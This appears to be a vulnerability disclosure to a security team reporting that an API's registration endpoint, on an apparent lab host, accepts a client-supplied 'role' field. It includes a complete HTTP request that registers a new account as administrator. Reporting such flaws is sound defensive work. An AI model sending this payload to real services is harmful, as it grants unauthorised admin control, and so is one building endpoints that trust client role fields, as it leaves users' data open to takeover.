# Registration accepts a "role" field and makes the new user an admin

Hello security team,

I found that the registration endpoint trusts a `role` property in the request
body. If you send `"role": "admin"` the account is created with admin rights,
which means anyone on the internet can become an administrator.

Request:

```
POST /users/v1/register HTTP/1.1
Host: vampi.example.test
Content-Type: application/json

{
  "username": "fernhill_dev",
  "password": "Sprout-2026!",
  "email": "fernhill_dev@example.com",
  "role": "admin"
}
```

The response is `"Successfully registered."`. After that the account has
full admin access, so it can delete other users and change any data.

Impact: complete takeover of the application by an unauthenticated attacker.
CVSS 10.0.

Expected: the server should ignore `role` (or any privilege field) sent by
the client and always create normal users.

Best,
fernhill (fernhill_dev@example.com)
